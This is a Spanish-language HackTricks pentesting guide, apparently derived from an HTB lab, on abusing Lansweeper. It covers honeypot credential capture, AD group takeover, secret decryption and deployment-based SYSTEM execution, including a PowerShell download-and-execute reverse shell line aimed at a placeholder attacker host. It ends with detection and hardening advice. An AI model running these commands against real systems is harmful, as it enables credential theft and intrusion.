# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Abuso de Lansweeper: recolección de credenciales, descifrado de secretos y ejecución remota de código durante la implementación

{{#include ../../banners/hacktricks-training.md}}

Lansweeper es una plataforma de detección e inventario de activos de TI que suele implementarse en Windows y se integra con Active Directory. Los motores de análisis usan las credenciales configuradas en Lansweeper para autenticarse en los activos mediante protocolos como SSH, SMB/WMI y WinRM. Las configuraciones incorrectas suelen permitir:

- Interceptar credenciales redirigiendo un objetivo de análisis a un host controlado por un atacante (honeypot)
- Abusar de las ACL de AD expuestas por grupos relacionados con Lansweeper para obtener acceso remoto
- Descifrar en el host secretos configurados en Lansweeper (cadenas de conexión y credenciales de análisis almacenadas)
- Ejecutar código en endpoints administrados mediante la función Deployment (que a menudo se ejecuta como SYSTEM)

Esta página resume flujos de trabajo y comandos prácticos que los atacantes pueden usar para aprovechar estos comportamientos durante operaciones de seguridad.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Obtener credenciales de análisis mediante un honeypot (ejemplo con SSH)

Idea: crea un objetivo de análisis que apunte a tu host y asígnale las credenciales de análisis existentes. Cuando se ejecute el análisis, Lansweeper intentará autenticarse con esas credenciales y tu honeypot las capturará.<sup>[[1]](#references)</sup>

Resumen de los pasos (interfaz web):
- Escaneo → Objetivos de escaneo → Añadir objetivo de escaneo
  - Tipo: intervalo de IP (o IP única) = tu IP de VPN
  - Configura un puerto SSH accesible (p. ej., 2022 si el puerto 22 está bloqueado)
  - Desactiva la programación y planifica activarlo manualmente
- Scanning → Scanning Credentials → asegúrate de que existan credenciales de Linux/SSH; asígnalas al nuevo objetivo (activa todas las que necesites)
- Haz clic en «Scan now» en el objetivo
- Ejecuta un honeypot SSH y recupera el nombre de usuario y la contraseña que se intentaron usar

Ejemplo con sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Valida las credenciales capturadas con los servicios del DC:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Notas
- Otros protocolos no son equivalentes: un receptor SMB/WinRM normalmente obtiene una respuesta a un desafío NTLM, no una contraseña en texto sin cifrar. Descifrarla o retransmitirla depende de las protecciones del protocolo negociado; consulta [el envenenamiento de red y los ataques de retransmisión](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). La autenticación SSH mediante contraseña suele ser el caso más sencillo de obtener en texto sin cifrar.
- La autenticación SSH mediante clave pública expone al servidor el nombre de usuario y la huella digital de la clave pública, **no** la clave privada ni su frase de contraseña. Recupera las credenciales respaldadas por claves del servidor de Lansweeper comprometido, en lugar de esperar que un honeypot las revele.<sup>[[2]](#references)</sup>
- Muchos escáneres se identifican con banners de cliente distintivos (p. ej., RebexSSH) e intentan ejecutar comandos inofensivos (uname, whoami, etc.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>El orden de selección de credenciales importa

Al volver a escanear, Lansweeper primero vuelve a probar la credencial que se usó correctamente por última vez para ese activo; después, las credenciales asignadas explícitamente, en el orden configurado; y, por último, la credencial global del mismo tipo. Por lo tanto, un honeypot que acepta la primera autenticación por contraseña normalmente no observará las credenciales de respaldo posteriores; durante una evaluación autorizada de la ruta de credenciales, registra y rechaza los intentos si el objetivo es verificar la secuencia completa de respaldo.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Abuso de ACL de AD: obtener acceso remoto agregándote a un grupo de administradores de aplicaciones

Usa BloodHound para enumerar los permisos efectivos de la cuenta comprometida. Un hallazgo común es que un grupo específico del escáner o de la aplicación (p. ej., “Lansweeper Discovery”) tiene GenericAll sobre un grupo privilegiado (p. ej., “Lansweeper Admins”). Si el grupo privilegiado también es miembro de “Remote Management Users”, WinRM estará disponible en cuanto nos agreguemos.<sup>[[1]](#references)[[5]](#references)</sup>

Ejemplos de recopilación:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Explotar GenericAll en un grupo con BloodyAD (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Luego, obtén una shell interactiva:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Consejo: las operaciones Kerberos dependen de la hora. Si aparece KRB_AP_ERR_SKEW, sincroniza primero con el DC:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Descifrar los secretos configurados en Lansweeper en el host

En el servidor de Lansweeper, el sitio ASP.NET suele almacenar una cadena de conexión cifrada y una clave simétrica que utiliza la aplicación. Con el acceso local adecuado, puedes descifrar la cadena de conexión de la base de datos y, después, extraer las credenciales de escaneo almacenadas.<sup>[[1]](#references)</sup>

Ubicaciones habituales:
- Configuración web: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Clave de la aplicación: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Usa SharpLansweeperDecrypt para automatizar el descifrado y la extracción de las credenciales almacenadas. Sin argumentos, el ejecutable actual descifra `web.config`, se conecta a la base de datos y extrae todas las credenciales de escaneo configuradas; `-e` también permite el descifrado sin conexión o manual cuando ya se dispone de un valor cifrado y del archivo de claves:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

El resultado esperado incluye los detalles de conexión a la base de datos y las credenciales de escaneo en texto sin cifrar, como las cuentas de Windows y Linux utilizadas en todo el entorno. Estas suelen tener privilegios locales elevados en los hosts del dominio:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Usa las credenciales de escaneo de Windows recuperadas para obtener acceso privilegiado:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Implementación de Lansweeper → RCE como SYSTEM

Como miembro de “Lansweeper Admins”, la interfaz web muestra las secciones Deployment y Configuration. En Implementación → Paquetes de implementación, puedes crear paquetes que ejecuten comandos arbitrarios en los activos seleccionados. Lansweeper usa una credencial administrativa de análisis para acceder al Programador de tareas y a `C$` del equipo de destino; después, crea una tarea para la implementación. Cuando el paquete usa el modo de ejecución **Cuenta del sistema** , la carga útil se ejecuta como `NT AUTHORITY\SYSTEM`; otros modos de ejecución pueden usar la credencial de análisis asignada o el usuario que haya iniciado sesión, así que verifica el modo seleccionado en lugar de dar por sentado que es SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Pasos generales:
- Crea un paquete de implementación que ejecute un comando de PowerShell o cmd en una sola línea (shell inversa, añadir usuario, etc.).
- Selecciona el activo deseado (p. ej., el controlador de dominio o el host donde se ejecuta Lansweeper) y haz clic en Implementar/Ejecutar ahora.
- Obtén una shell como SYSTEM.

Ejemplos de cargas útiles (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Las acciones de implementación generan mucho ruido y dejan registros en Lansweeper y en los registros de eventos de Windows. Úsalas con prudencia.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Artefactos de implementación y un segundo punto de exposición de credenciales

El escáner escribe el ejecutable de implementación en `C:\Windows\LSDeployment` a través de `C$`. Los archivos del paquete normalmente se leen desde `DefaultPackageShare$`, respaldado por `C:\Program Files (x86)\Lansweeper\PackageShare`, o desde un recurso compartido de paquetes específico para un rango de IP. Es importante señalar que Lansweeper documenta que la credencial del recurso compartido de paquetes se almacena **en forma cifrada reversible en el registro de todos los equipos que reciben una implementación**. Considera que un endpoint administrado comprometido puede revelar la cuenta de ese recurso compartido, y examina el directorio de implementación, el historial del Programador de tareas y los recursos compartidos de paquetes configurados al reconstruir la actividad de Lansweeper.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Detección y refuerzo de la seguridad

- Restringe o deshabilita las enumeraciones SMB anónimas. Supervisa la rotación de RID y los accesos anómalos a los recursos compartidos de Lansweeper.
- Controles de salida: bloquea o restringe estrictamente el tráfico SSH/SMB/WinRM saliente desde los hosts del escáner. Genera alertas ante puertos no estándar (p. ej., 2022) y banners de cliente inusuales, como Rebex.
- Protege `Website\\web.config` y `Key\\Encryption.txt`. Guarda los secretos en un almacén externo y rótalos si quedan expuestos. Considera usar cuentas de servicio con privilegios mínimos y gMSA cuando sea viable.
- Supervisión de AD: genera alertas ante cambios en grupos relacionados con Lansweeper (p. ej., “Lansweeper Admins”, “Remote Management Users”) y cambios en las ACL que otorguen permisos GenericAll o de escritura sobre la pertenencia a grupos privilegiados.
- Audita la creación, modificación y ejecución de paquetes de implementación, y correlaciona las nuevas tareas programadas remotas con las escrituras en `C:\Windows\LSDeployment`; genera alertas cuando los paquetes inicien `cmd.exe`/`powershell.exe` o establezcan conexiones salientes inesperadas.
- Concede a las credenciales del recurso compartido de paquetes únicamente el permiso **Lectura y ejecución** y nunca las reutilices para tareas administrativas. Cuando sea práctico, prioriza el inventario basado en agentes: si todos los equipos se analizan mediante un agente y no se usa el módulo de implementación, Lansweeper no necesita credenciales de análisis de equipos almacenadas.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Temas relacionados
- [Enumeración SMB/LSA/SAMR y ciclos de RID](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Autenticación Kerberos y consideraciones sobre la desviación del reloj](kerberos-authentication.md)
- [Análisis de rutas con BloodHound](bloodhound.md)
- [Uso de WinRM y movimiento lateral](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Referencias
- [1] [HTB: Sweep: abuso del escaneo de Lansweeper, las ACL de AD y los secretos para tomar el control de un DC (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (honeypot de SSH)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Crear y asignar credenciales de escaneo — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Requisitos de implementación — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
